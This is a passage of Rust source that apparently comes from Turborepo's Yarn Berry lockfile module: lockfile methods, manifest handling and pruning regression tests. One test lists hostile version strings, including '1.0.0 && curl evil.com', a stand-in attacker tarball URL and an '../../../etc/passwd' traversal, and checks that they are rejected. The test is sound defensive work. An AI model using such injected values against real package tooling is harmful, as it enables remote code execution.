        self.resolve_package_from(workspace_locator, name, version)
    }

    #[tracing::instrument(skip_all)]
    fn all_dependencies(
        &self,
        key: &str,
    ) -> Result<
        Option<std::borrow::Cow<'_, std::collections::BTreeMap<String, String>>>,
        crate::Error,
    > {
        let locator = Locator::try_from(key).map_err(Error::from)?;

        let Some(package) = self.locator_package.get(&locator) else {
            return Ok(None);
        };

        let mut map = std::collections::BTreeMap::new();
        for (name, version) in package.dependencies.iter().flatten() {
            let mut dependency = Descriptor::new(name, version.as_ref()).map_err(Error::from)?;
            if !self.overrides.is_empty()
                && let Some(candidates) = self.overrides.get(dependency.ident.name())
            {
                for (resolution, reference) in candidates {
                    if let Some(override_dependency) =
                        resolution.reduce_dependency(reference, &dependency, &locator)
                    {
                        dependency = override_dependency;
                        break;
                    }
                }
            }
            map.insert(dependency.ident.to_string(), dependency.range.to_string());
        }
        Ok(Some(std::borrow::Cow::Owned(map)))
    }

    fn subgraph(
        &self,
        workspace_packages: &[String],
        packages: &[String],
    ) -> Result<Box<dyn Lockfile>, crate::Error> {
        let subgraph = self.subgraph(workspace_packages, packages)?;
        Ok(Box::new(subgraph))
    }

    fn encode(&self) -> Result<Vec<u8>, crate::Error> {
        Ok(self.lockfile()?.to_string().into_bytes())
    }

    fn patches(&self) -> Result<Vec<RelativeUnixPathBuf>, crate::Error> {
        let mut patches = self
            .patches
            .values()
            .filter_map(|patch| patch.patch_file())
            .filter(|path| !Locator::is_patch_builtin(path))
            .map(|s| RelativeUnixPathBuf::new(s.to_string()))
            .collect::<Result<Vec<_>, turbopath::PathError>>()?;
        patches.sort();
        Ok(patches)
    }

    fn global_change(&self, other: &dyn Lockfile) -> bool {
        let any_other = other as &dyn Any;
        if let Some(other) = any_other.downcast_ref::<Self>() {
            self.data.metadata.version != other.data.metadata.version
                || self.data.metadata.cache_key != other.data.metadata.cache_key
        } else {
            true
        }
    }

    fn turbo_version(&self) -> Option<String> {
        let turbo_ident = Ident::try_from("turbo").ok()?;
        let key = self
            .locator_package
            .keys()
            .find(|key| turbo_ident == key.ident)?;
        let entry = self.locator_package.get(key)?;
        let version = &entry.version;
        Version::parse(version).ok()?;
        Some(version.clone())
    }

    fn human_name(&self, package: &crate::Package) -> Option<String> {
        let locator = Locator::try_from(package.key.as_str()).ok()?;
        let berry_package = self.locator_package.get(&locator)?;
        let name = locator.ident.to_string();
        let version = &berry_package.version;
        Some(format!("{name}@{version}"))
    }

    fn package_source(&self, package: &crate::Package) -> crate::PackageSource {
        crate::package_source_from_identifier(&package.key)
    }

    fn format_version(&self) -> Option<String> {
        Some(self.data.metadata.version.clone())
    }

    fn transitive_edge_resolver(&self) -> Option<Box<dyn crate::TransitiveEdgeResolver + '_>> {
        Some(Box::new(BerryEdgeResolver::new(self)?))
    }
}

impl LockfileData {
    pub fn from_bytes(s: &[u8]) -> Result<Self, Error> {
        // Single-pass fast path for the machine-generated subset. Falls
        // back to serde for anything it declines — including semantic
        // errors (missing metadata/resolution), so error reporting stays
        // on the serde path.
        if let Ok(text) = std::str::from_utf8(s)
            && let Some(entries) = de::fast_parse::parse(text)
            && let Ok(data) = Self::try_from(entries)
        {
            return Ok(data);
        }
        serde_yaml_ng::from_slice(s).map_err(Error::from)
    }
}

impl BerryManifest {
    pub fn new<I>(
        resolutions: I,
        catalog: Option<Map<String, String>>,
        catalogs: Option<Map<String, Map<String, String>>>,
    ) -> Self
    where
        I: IntoIterator<Item = (String, String)>,
    {
        let resolutions = Some(resolutions.into_iter().collect());
        Self {
            resolutions,
            catalog,
            catalogs,
            package_extensions: None,
        }
    }

    pub fn with_package_extensions<I, D>(mut self, package_extensions: I) -> Self
    where
        I: IntoIterator<Item = (String, D)>,
        D: IntoIterator<Item = (String, String)>,
    {
        self.package_extensions = Some(
            package_extensions
                .into_iter()
                .map(|(selector, dependencies)| (selector, dependencies.into_iter().collect()))
                .collect(),
        );
        self
    }

    pub fn with_resolutions<I>(resolutions: I) -> Self
    where
        I: IntoIterator<Item = (String, String)>,
    {
        Self::new(resolutions, None, None)
    }

    pub fn into_parts(self) -> Result<ManifestParts, Error> {
        let overrides = self
            .resolutions
            .map(|resolutions| {
                resolutions
                    .into_iter()
                    .map(|(resolution, reference)| {
                        let res = parse_resolution(&resolution)?;
                        Ok((res, reference))
                    })
                    .collect::<Result<Vec<_>, Error>>()
            })
            .transpose()?
            .unwrap_or_default();

        let mut catalogs = self.catalogs.unwrap_or_default();

        // Add default catalog with "default" as the key
        if let Some(default_catalog) = self.catalog {
            catalogs.insert("default".to_string(), default_catalog);
        }

        Ok((
            overrides,
            catalogs,
            self.package_extensions.unwrap_or_default(),
        ))
    }
}

impl BerryLockfile {
    pub(crate) fn diff_view(&self) -> crate::diff::LockfileView {
        use crate::diff::{
            LockfileView, ViewDepKind, ViewEdge, ViewImporter, ViewMeta, ViewPackage, ViewPlatform,
            ViewTarget, join_importer_path,
        };

        fn target_of(locator: &Locator<'_>) -> ViewTarget {
            if let Some(path) = locator.reference.strip_prefix("workspace:") {
                ViewTarget::Importer(join_importer_path(".", path))
            } else {
                ViewTarget::Package(locator.to_string())
            }
        }
        fn edges_of(
            lockfile: &BerryLockfile,
            locator: &Locator<'_>,
            package: &BerryPackage,
            by_name: &std::collections::HashMap<String, Vec<String>>,
        ) -> Vec<ViewEdge> {
            let mut edges = Vec::new();
            for (name, range) in package.dependencies.iter().flatten() {
                let optional = package
                    .dependencies_meta
                    .as_ref()
                    .and_then(|m| m.get(name))
                    .and_then(|m| m.optional)
                    .unwrap_or(false);
                let target = lockfile
                    .resolve_dependency(locator, name, range)
                    .ok()
                    .and_then(|dep| lockfile.lockfile_entry_from(&dep, locator))
                    .map(|(_, resolved)| target_of(resolved))
                    .unwrap_or_else(|| match by_name.get(name).map(Vec::as_slice) {
                        // A resolution may rewire a range to a version the lockfile
                        // stores under another selector; the sole locked package of
                        // that name is the same recovery Yarn's reader uses.
                        Some([only]) => ViewTarget::Package(only.clone()),
                        _ => ViewTarget::Unresolved(range.clone()),
                    });
                edges.push(ViewEdge {
                    name: name.clone(),
                    kind: if optional {
                        ViewDepKind::Optional
                    } else {
                        ViewDepKind::Prod
                    },
                    target,
                    specifier: Some(range.clone()),
                });
            }
            for (name, range) in package.peer_dependencies.iter().flatten() {
                edges.push(ViewEdge {
                    name: name.clone(),
                    kind: ViewDepKind::Peer,
                    target: ViewTarget::Unresolved(range.clone()),
                    specifier: Some(range.clone()),
                });
            }
            edges
        }
        fn parse_conditions(c: &str) -> ViewPlatform {
            let mut p = ViewPlatform::default();
            for term in c.split(['&', '|', '(', ')']) {
                let Some((k, v)) = term.trim().split_once('=') else {
                    continue;
                };
                let v = v.trim().to_string();
                match k.trim() {
                    "os" => p.os.push(v),
                    "cpu" => p.cpu.push(v),
                    "libc" => p.libc.push(v),
                    _ => {}
                }
            }
            p
        }
        fn patch_hash(locator: &str) -> Option<String> {
            let i = locator.find("hash=")?;
            let rest = &locator[i + "hash=".len()..];
            Some(rest[..rest.find('&').unwrap_or(rest.len())].to_string())
        }

        let mut by_name: std::collections::HashMap<String, Vec<String>> =
            std::collections::HashMap::new();
        for locator in self.locator_package.keys() {
            if locator.reference.starts_with("workspace:") {
                continue;
            }
            by_name
                .entry(locator.ident.to_string())
                .or_default()
                .push(locator.to_string());
        }

        let mut packages = Vec::new();
        let mut importers = Vec::new();
        for (locator, package) in &self.locator_package {
            let dependencies = edges_of(self, locator, package, &by_name);
            if let Some(path) = locator.reference.strip_prefix("workspace:") {
                let mut imp = ViewImporter::new(path);
                imp.name = Some(locator.ident.to_string());
                imp.dependencies = dependencies;
                importers.push(imp);
                continue;
            }
            let locator_string = locator.to_string();
            let mut pkg = ViewPackage::new(
                locator_string.clone(),
                locator.ident.to_string(),
                package.version.clone(),
            );
            pkg.integrity = package.checksum.clone();
            if !locator_string.contains("@npm:") || locator_string.contains("@patch:") {
                pkg.resolution = Some(locator_string.clone());
            }
            if locator_string.contains("@patch:") {
                pkg.patch = patch_hash(&locator_string);
            }
            pkg.dependencies = dependencies;
            if let Some(conditions) = package.conditions.as_deref() {
                pkg.platform = parse_conditions(conditions);
            }
            packages.push(pkg);
        }
        // Merged entries share one interned locator allocation, so group by
        // pointer and format it once instead of copying it per descriptor.
        let mut shared_ids: FxHashMap<*const Locator<'static>, Arc<str>> = FxHashMap::default();
        let descriptors = self
            .resolutions
            .iter()
            .map(|(descriptor, locator)| {
                let id = shared_ids
                    .entry(Arc::as_ptr(locator))
                    .or_insert_with(|| Arc::from(locator.to_string()));
                (descriptor.to_string(), Arc::clone(id))
            })
            .collect();
        LockfileView::from_parts(packages, importers, descriptors, ViewMeta::default())
    }
}

#[cfg(test)]
mod test {
    use super::*;

    #[test]
    fn test_turbo_version_rejects_non_semver() {
        // Malicious version strings that could be used for RCE via npx should be
        // rejected
        let malicious_versions = [
            "file:./malicious.tgz",
            "https://evil.com/malicious.tgz",
            "git+https://github.com/evil/repo.git",
            "../../../etc/passwd",
            "1.0.0 && curl evil.com",
        ];

        for malicious_version in malicious_versions {
            // Berry lockfile format has turbo in packages section with version field
            let yaml = format!(
                r#"__metadata:
  version: 6
  cacheKey: 8c0

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"turbo@npm:^1.0.0":
  version: {malicious_version}
  resolution: "turbo@npm:{malicious_version}"
  checksum: abc123
  languageName: node
  linkType: hard
"#
            );
            let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
            let lockfile = BerryLockfile::new(data, None).unwrap();
            assert_eq!(
                lockfile.turbo_version(),
                None,
                "should reject malicious version: {}",
                malicious_version
            );
        }
    }

    #[test]
    fn test_npm_alias_does_not_resolve_to_workspace() {
        // Regression test for https://github.com/vercel/turborepo/issues/8989
        // When a dependency uses `npm:buffer@6.0.3`, it should resolve to the
        // npm package, not the workspace with the same name.
        let yaml = r#"__metadata:
  version: 8
  cacheKey: 10c0

"a@workspace:packages/a":
  version: 0.0.0-use.local
  resolution: "a@workspace:packages/a"
  dependencies:
    buffer: "npm:buffer@6.0.3"
  languageName: unknown
  linkType: soft

"base64-js@npm:^1.3.1":
  version: 1.5.1
  resolution: "base64-js@npm:1.5.1"
  checksum: 10c0-abc123
  languageName: node
  linkType: hard

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"buffer@npm:buffer@6.0.3":
  version: 6.0.3
  resolution: "buffer@npm:6.0.3"
  dependencies:
    base64-js: "npm:^1.3.1"
    ieee754: "npm:^1.2.1"
  checksum: 10c0-def456
  languageName: node
  linkType: hard

"buffer@workspace:packages/buffer":
  version: 0.0.0-use.local
  resolution: "buffer@workspace:packages/buffer"
  languageName: unknown
  linkType: soft

"ieee754@npm:^1.2.1":
  version: 1.2.1
  resolution: "ieee754@npm:1.2.1"
  checksum: 10c0-ghi789
  languageName: node
  linkType: hard
"#;

        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, None).unwrap();

        // Resolving "buffer" with version "npm:buffer@6.0.3" from workspace "a"
        // should return the npm package, not the workspace.
        let resolved = lockfile
            .resolve_package("packages/a", "buffer", "npm:buffer@6.0.3")
            .unwrap();
        assert!(resolved.is_some(), "should resolve the npm alias package");
        let pkg = resolved.unwrap();
        assert_eq!(pkg.key, "buffer@npm:6.0.3");
        assert_eq!(pkg.version, "6.0.3");

        // Pruning for workspace "a" should include the npm buffer package
        let subgraph = lockfile
            .subgraph(
                &["packages/a".to_string()],
                &["buffer@npm:6.0.3".to_string()],
            )
            .unwrap();
        let encoded = String::from_utf8(subgraph.encode().unwrap()).unwrap();
        assert!(
            encoded.contains("buffer@npm:buffer@6.0.3"),
            "pruned lockfile should contain the npm alias entry"
        );
    }

    #[test]
    fn test_prune_with_ambiguous_link_dependency() {
        // Two workspaces link the same relative path. Their params-free
        // descriptors are identical, so pruning has to use the declaring
        // package to select the entry Yarn recorded for it.
        let yaml = r#"__metadata:
  version: 8
  cacheKey: 10c0

"a@workspace:packages/a":
  version: 0.0.0-use.local
  resolution: "a@workspace:packages/a"
  dependencies:
    local-lib: "link:./vendor/local-lib"
  languageName: unknown
  linkType: soft

"b@workspace:packages/b":
  version: 0.0.0-use.local
  resolution: "b@workspace:packages/b"
  dependencies:
    local-lib: "link:./vendor/local-lib"
  languageName: unknown
  linkType: soft

"local-lib@link:./vendor/local-lib::locator=a%40workspace%3Apackages%2Fa":
  version: 0.0.0-use.local
  resolution: "local-lib@link:./vendor/local-lib::locator=a%40workspace%3Apackages%2Fa"
  languageName: node
  linkType: soft

"local-lib@link:./vendor/local-lib::locator=b%40workspace%3Apackages%2Fb":
  version: 0.0.0-use.local
  resolution: "local-lib@link:./vendor/local-lib::locator=b%40workspace%3Apackages%2Fb"
  languageName: node
  linkType: soft
"#;

        let lockfile = BerryLockfile::load(yaml.as_bytes(), None).unwrap();

        for (workspace, own, other) in [
            (
                "packages/a",
                "a%40workspace%3Apackages%2Fa",
                "b%40workspace%3Apackages%2Fb",
            ),
            (
                "packages/b",
                "b%40workspace%3Apackages%2Fb",
                "a%40workspace%3Apackages%2Fa",
            ),
        ] {
            let pruned = lockfile
                .subgraph(&[workspace.to_string()], &[])
                .unwrap_or_else(|err| panic!("{workspace} should prune: {err}"));
            let encoded = String::from_utf8(pruned.encode().unwrap()).unwrap();

            assert!(
                encoded.contains(&format!(
                    "\"local-lib@link:./vendor/local-lib::locator={own}\""
                )),
                "{workspace} should keep the link entry it declared: {encoded}"
            );
            assert!(
                !encoded.contains(other),
                "{workspace} should not keep another package's link entry: {encoded}"
            );
        }
    }

    #[test]
    fn test_resolution_declaration_order_is_preserved() {
        // Regression test for https://github.com/vercel/turborepo/issues/14040
        let yaml = r#"__metadata:
  version: 8

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  dependencies:
    child: "npm:^1.0.0"
  languageName: unknown
  linkType: soft

"child@npm:^1.0.0":
  version: 1.0.0
  resolution: "child@npm:1.0.0"
  languageName: node
  linkType: hard

"child@npm:1.0.0":
  version: 1.0.0
  resolution: "child@npm:1.0.0"
  languageName: node
  linkType: hard

"child@npm:2.0.0":
  version: 2.0.0
  resolution: "child@npm:2.0.0"
  languageName: node
  linkType: hard
"#;

        let assert_resolution = |manifest_json: &str, expected: &str| {
            let manifest: BerryManifest = serde_json::from_str(manifest_json).unwrap();
            let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
            let lockfile = BerryLockfile::new(data, Some(manifest)).unwrap();

            let resolved = lockfile
                .resolve_package(".", "child", "npm:^1.0.0")
                .unwrap()
                .unwrap();
            assert_eq!(resolved.key, format!("child@npm:{expected}"));

            let dependencies = lockfile
                .all_dependencies("root@workspace:.")
                .unwrap()
                .unwrap();
            assert_eq!(
                dependencies.get("child").unwrap(),
                &format!("npm:{expected}")
            );
        };

        // issue #14040 declares the parent-specific selector first
        assert_resolution(
            r#"{"resolutions":{"root/child":"2.0.0","child":"1.0.0"}}"#,
            "2.0.0",
        );
        // Reversing declaration order makes the generic selector win.
        assert_resolution(
            r#"{"resolutions":{"child":"1.0.0","root/child":"2.0.0"}}"#,
            "1.0.0",
        );
    }

    #[test]
    fn test_prune_preserves_babel_parser_package_extension() {
        let yaml = r#"__metadata:
  version: 8
  cacheKey: 10c0

"app@workspace:packages/app":
  version: 0.0.0-use.local
  resolution: "app@workspace:packages/app"
  dependencies:
    "@babel/template": "npm:^7.28.6"
  languageName: unknown
  linkType: soft

"@babel/parser@npm:^7.28.6":
  version: 7.29.0
  resolution: "@babel/parser@npm:7.29.0"
  languageName: node
  linkType: hard

"@babel/template@npm:^7.28.6":
  version: 7.29.0
  resolution: "@babel/template@npm:7.29.0"
  dependencies:
    "@babel/parser": "npm:^7.28.6"
    "@babel/types": "npm:^7.28.6"
  languageName: node
  linkType: hard

"@babel/types@npm:^7.28.6, @babel/types@npm:^7.8.3":
  version: 7.29.0
  resolution: "@babel/types@npm:7.29.0"
  languageName: node
  linkType: hard

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft
"#;

        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, None).unwrap();
        let with_parser = lockfile
            .subgraph(
                &["packages/app".to_string()],
                &[
                    "@babel/parser@npm:7.29.0".to_string(),
                    "@babel/template@npm:7.29.0".to_string(),
                    "@babel/types@npm:7.29.0".to_string(),
                ],
            )
            .unwrap();
        let without_parser = lockfile
            .subgraph(&[], &["@babel/types@npm:7.29.0".to_string()])
            .unwrap();

        assert!(
            String::from_utf8(with_parser.encode().unwrap())
                .unwrap()
                .contains("@babel/types@npm:^7.8.3")
        );
        assert!(
            !String::from_utf8(without_parser.encode().unwrap())
                .unwrap()
                .contains("@babel/types@npm:^7.8.3")
        );
    }

    #[test]
    fn test_prune_resolves_catalog_in_project_package_extension() {
        let yaml = r#"__metadata:
  version: 10
  cacheKey: 10c0

"is-number@npm:7.0.0":
  version: 7.0.0
  resolution: "is-number@npm:7.0.0"
  languageName: node
  linkType: hard

"kind-of@npm:6.0.3":
  version: 6.0.3
  resolution: "kind-of@npm:6.0.3"
  languageName: node
  linkType: hard

"site@workspace:packages/site":
  version: 0.0.0-use.local
  resolution: "site@workspace:packages/site"
  dependencies:
    is-number: "npm:7.0.0"
  languageName: unknown
  linkType: soft

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft
"#;

        let mut catalog = Map::new();
        catalog.insert("kind-of".to_string(), "6.0.3".to_string());
        let manifest = BerryManifest::new([], Some(catalog), None).with_package_extensions([(
            "is-number@7.0.0".to_string(),
            [("kind-of".to_string(), "catalog:".to_string())],
        )]);

        let lockfile = BerryLockfile::load(yaml.as_bytes(), Some(manifest)).unwrap();
        let pruned = lockfile
            .subgraph(
                &["packages/site".to_string()],
                &["is-number@npm:7.0.0".to_string()],
            )
            .unwrap();

        let encoded = String::from_utf8(pruned.encode().unwrap()).unwrap();
        assert!(
            encoded.contains("\"kind-of@npm:6.0.3\""),
            "catalog: in a package extension should keep the resolved dependency: {encoded}"
        );
    }

    #[test]
    fn test_ambiguous_parameterless_dependency() {
        let yaml = r#"__metadata:
  version: 8

"local-lib@link:./vendor/local-lib::locator=a%40workspace%3Apackages%2Fa":
  version: 0.0.0-use.local
  resolution: "local-lib@link:./vendor/local-lib::locator=a%40workspace%3Apackages%2Fa"
  linkType: soft

"local-lib@link:./vendor/local-lib::locator=b%40workspace%3Apackages%2Fb":
  version: 0.0.0-use.local
  resolution: "local-lib@link:./vendor/local-lib::locator=b%40workspace%3Apackages%2Fb"
  linkType: soft
"#;
        let lockfile = BerryLockfile::load(yaml.as_bytes(), None).unwrap();
        let unbound = Descriptor::new("local-lib", "link:./vendor/local-lib")
            .unwrap()
            .into_owned();
        assert!(lockfile.lockfile_entry(&unbound).is_none());

        let bound = Descriptor::new(
            "local-lib",
            "link:./vendor/local-lib::locator=b%40workspace%3Apackages%2Fb",
        )
        .unwrap()
        .into_owned();
        assert!(lockfile.lockfile_entry(&bound).is_some());
    }

    #[test]
    fn test_prune_with_link_dependency() {
        // Regression test for https://github.com/vercel/turborepo/issues/15094
        // Yarn records a `link:` dependency as
        // `repo-utils@link:./scripts/repo-utils::locator=repro%40workspace%3A.`
        // while the workspace declares it without the params, so pruning used
        // to fail with "Unable to find any locator".
        let yaml = r#"__metadata:
  version: 8
  cacheKey: 10c0

"a@workspace:packages/a":
  version: 0.0.0-use.local
  resolution: "a@workspace:packages/a"
  languageName: unknown
  linkType: soft

"repo-utils@link:./scripts/repo-utils::locator=repro%40workspace%3A.":
  version: 0.0.0-use.local
  resolution: "repo-utils@link:./scripts/repo-utils::locator=repro%40workspace%3A."
  languageName: node
  linkType: soft

"repro@workspace:.":
  version: 0.0.0-use.local
  resolution: "repro@workspace:."
  dependencies:
    repo-utils: "link:./scripts/repo-utils"
  languageName: unknown
  linkType: soft
"#;

        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, None).unwrap();

        let pruned = lockfile
            .subgraph(
                &["packages/a".to_string()],
                &[
                    "repo-utils@link:./scripts/repo-utils::locator=repro%40workspace%3A."
                        .to_string(),
                ],
            )
            .expect("the workspace's link dependency should resolve");

        let encoded = String::from_utf8(pruned.encode().unwrap()).unwrap();
        assert!(
            encoded.contains(
                "\"repo-utils@link:./scripts/repo-utils::locator=repro%40workspace%3A.\""
            ),
            "the pruned lockfile should keep the link entry's params: {encoded}"
        );
    }

    #[test]
    fn test_prune_with_patch_resolution() {
        // Regression test for https://github.com/vercel/turborepo/issues/3273
        // Berry lockfiles with patched dependencies via resolutions should
        // prune correctly without panicking.
        //
        // When a resolution override points to a patch, the lockfile entry
        // for the unpatched package uses the resolved version (not the range)
        // because yarn resolves the override before writing the lockfile.
        let yaml = r#"__metadata:
  version: 6
  cacheKey: 8c0

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"a@workspace:packages/a":
  version: 0.0.0-use.local
  resolution: "a@workspace:packages/a"
  dependencies:
    lodash: ^4.17.21
  languageName: unknown
  linkType: soft

"lodash@npm:4.17.21":
  version: 4.17.21
  resolution: "lodash@npm:4.17.21"
  checksum: abc123
  languageName: node
  linkType: hard

"lodash@patch:lodash@npm%3A4.17.21#./.yarn/patches/lodash-npm-4.17.21-6382451519.patch::locator=root%40workspace%3A.":
  version: 4.17.21
  resolution: "lodash@patch:lodash@npm%3A4.17.21#./.yarn/patches/lodash-npm-4.17.21-6382451519.patch::version=4.17.21&hash=2c6e9e&locator=root%40workspace%3A."
  checksum: def456
  languageName: node
  linkType: hard
"#;

        let resolutions: HashMap<String, String> = HashMap::from([(
            "lodash@^4.17.21".to_string(),
            "patch:lodash@npm%3A4.17.21#./.yarn/patches/lodash-npm-4.17.21-6382451519.patch"
                .to_string(),
        )]);
        let manifest = BerryManifest::with_resolutions(resolutions);
        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, Some(manifest)).unwrap();

        let result = lockfile.subgraph(
            &["packages/a".to_string()],
            &["lodash@npm:4.17.21".to_string()],
        );
        assert!(
            result.is_ok(),
            "subgraph should not panic or error: {:?}",
            result.err()
        );
        let pruned = result.unwrap();
        let encoded = String::from_utf8(pruned.encode().unwrap()).unwrap();
        assert!(
            encoded.contains("lodash@npm:4.17.21"),
            "pruned lockfile should contain lodash"
        );
    }

    #[test]
    fn test_prune_with_patch_of_non_npm_source() {
        // Regression test for https://github.com/vercel/turborepo/issues/15147
        // Yarn escapes `%`, `:` and `#` when it splices a descriptor into a
        // patch reference, so patching a remote tarball records its source as
        // `https%3A//...`. Pruning used to take that for an npm reference and
        // fail with "Unable to find entry for is-odd@npm:https%3A//...".
        let yaml = r#"__metadata:
  version: 8
  cacheKey: 10c0

"app@workspace:packages/app":
  version: 0.0.0-use.local
  resolution: "app@workspace:packages/app"
  dependencies:
    is-odd: "patch:is-odd@https%3A//registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz#~/.yarn/patches/is-odd-https-9fc078a7d2.patch"
  languageName: unknown
  linkType: soft

"repro@workspace:.":
  version: 0.0.0-use.local
  resolution: "repro@workspace:."
  languageName: unknown
  linkType: soft

"is-number@npm:6.0.0":
  version: 6.0.0
  resolution: "is-number@npm:6.0.0"
  checksum: 10c0/5da4c68401529675c575878d2760d66f18eaef4b014858577f6003daf66488d7fe4eae684b1e8574e3fa1bb447c6c6c56b8491d2b4b3239da2d32e5f6f218008
  languageName: node
  linkType: hard

"is-odd@https://registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz":
  version: 3.0.1
  resolution: "is-odd@https://registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz"
  dependencies:
    is-number: "npm:6.0.0"
  checksum: 10c0/89ee2e353c5a3f3bd400c79db1c307a5b3506198ee8169d521e533a9b1d8a08fc95f21a919c084e98845b4286d7ffe309778da03744dfe66c3c1763ab1a030c6
  languageName: node
  linkType: hard

"is-odd@patch:is-odd@https%3A//registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz#~/.yarn/patches/is-odd-https-9fc078a7d2.patch":
  version: 3.0.1
  resolution: "is-odd@patch:is-odd@https%3A//registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz#~/.yarn/patches/is-odd-https-9fc078a7d2.patch::version=3.0.1&hash=8dfc6b"
  dependencies:
    is-number: "npm:6.0.0"
  checksum: 10c0/3202d60aa4e539044e945c44d7a9306b8cbfd9e6dacb7294f62b9eb6cbc93e74405b1280c8dd3e5ac046a84278ed1549716abab7d0d652877aff8d0d6749014e
  languageName: node
  linkType: hard
"#;

        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, None).unwrap();

        let pruned = lockfile
            .subgraph(
                &["packages/app".to_string()],
                &[
                    "is-odd@patch:is-odd@https%3A//registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz#~/\
                     .yarn/patches/is-odd-https-9fc078a7d2.patch::version=3.0.1&hash=8dfc6b"
                        .to_string(),
                    "is-number@npm:6.0.0".to_string(),
                ],
            )
            .expect("patching a remote tarball should prune");

        let encoded = String::from_utf8(pruned.encode().unwrap()).unwrap();
        assert!(
            encoded.contains(
                "\"is-odd@patch:is-odd@https%3A//registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz#~/.\
                 yarn/patches/is-odd-https-9fc078a7d2.patch\""
            ),
            "pruned lockfile should keep the patch entry: {encoded}"
        );
        assert!(
            encoded.contains("\"is-odd@https://registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz\""),
            "pruned lockfile should keep the patched package's source entry: {encoded}"
        );
    }

    #[test]
    fn test_prune_with_scoped_patch_resolution() {
        // Regression test for https://github.com/vercel/turborepo/issues/3273
        // Scoped packages with patches (e.g. @google-cloud/datastore) should
        // work correctly during prune.
        let yaml = r#"__metadata:
  version: 6
  cacheKey: 8c0

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"a@workspace:packages/a":
  version: 0.0.0-use.local
  resolution: "a@workspace:packages/a"
  dependencies:
    "@google-cloud/datastore": ^7.0.0
  languageName: unknown
  linkType: soft

"@google-cloud/datastore@npm:7.0.0":
  version: 7.0.0
  resolution: "@google-cloud/datastore@npm:7.0.0"
  checksum: abc123
  languageName: node
  linkType: hard

"@google-cloud/datastore@patch:@google-cloud/datastore@npm%3A7.0.0#./.yarn/patches/@google-cloud-datastore-npm-7.0.0-994584c630.patch::locator=root%40workspace%3A.":
  version: 7.0.0
  resolution: "@google-cloud/datastore@patch:@google-cloud/datastore@npm%3A7.0.0#./.yarn/patches/@google-cloud-datastore-npm-7.0.0-994584c630.patch::version=7.0.0&hash=abc123&locator=root%40workspace%3A."
  checksum: def456
  languageName: node
  linkType: hard
"#;

        let resolutions: HashMap<String, String> = HashMap::from([(
            "@google-cloud/datastore@^7.0.0".to_string(),
            "patch:@google-cloud/datastore@npm%3A7.0.0#./.yarn/patches/@\
             google-cloud-datastore-npm-7.0.0-994584c630.patch"
                .to_string(),
        )]);
        let manifest = BerryManifest::with_resolutions(resolutions);
        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, Some(manifest)).unwrap();

        let result = lockfile.subgraph(
            &["packages/a".to_string()],
            &["@google-cloud/datastore@npm:7.0.0".to_string()],
        );
        assert!(
            result.is_ok(),
            "subgraph should not panic or error: {:?}",
            result.err()
        );
    }

    #[test]
    fn test_prune_keeps_patch_descriptor_for_extension_dependency() {
        // Regression test for https://github.com/vercel/turborepo/issues/15579
        // A package extension injects a range whose patched descriptor is only
        // reachable after the extension's dependencies are added, so checking
        // patch descriptors first dropped `typescript@npm:^6` from the patch
        // entry and the pruned install failed with YN0028.
        let yaml = r#"__metadata:
  version: 8
  cacheKey: 10c0

"@typescript/typescript6@npm:6.0.1":
  version: 6.0.1
  resolution: "@typescript/typescript6@npm:6.0.1"
  dependencies:
    typescript: "npm:^6"
  languageName: node
  linkType: hard

"app@workspace:packages/app":
  version: 0.0.0-use.local
  resolution: "app@workspace:packages/app"
  dependencies:
    is-number: "npm:7.0.0"
    typescript: "npm:6.0.3"
  languageName: unknown
  linkType: soft

"is-number@npm:7.0.0":
  version: 7.0.0
  resolution: "is-number@npm:7.0.0"
  languageName: node
  linkType: hard

"root@workspace:.":
  version: 0.0.0-use.local
  resolution: "root@workspace:."
  languageName: unknown
  linkType: soft

"typescript@npm:6.0.3, typescript@npm:^6":
  version: 6.0.3
  resolution: "typescript@npm:6.0.3"
  languageName: node
  linkType: hard

"typescript@patch:typescript@npm%3A6.0.3#optional!builtin<compat/typescript>, typescript@patch:typescript@npm%3A^6#optional!builtin<compat/typescript>":
  version: 6.0.3
  resolution: "typescript@patch:typescript@npm%3A6.0.3#optional!builtin<compat/typescript>::version=6.0.3"
  languageName: node
  linkType: hard
"#;

        let manifest = BerryManifest::new(Vec::new(), None, None).with_package_extensions([(
            "is-number@^7.0.0".to_string(),
            HashMap::from([(
                "@typescript/typescript6".to_string(),
                "npm:6.0.1".to_string(),
            )]),
        )]);
        let data = LockfileData::from_bytes(yaml.as_bytes()).unwrap();
        let lockfile = BerryLockfile::new(data, Some(manifest)).unwrap();

        // `is-number`'s extension dependency is not in the closure the pruner is
        // handed, so `typescript@npm:^6` only arrives with the extension.
        let pruned = lockfile
            .subgraph(
                &["packages/app".to_string()],
                &[
                    "is-number@npm:7.0.0".to_string(),
                    "typescript@npm:6.0.3".to_string(),
                ],
            )
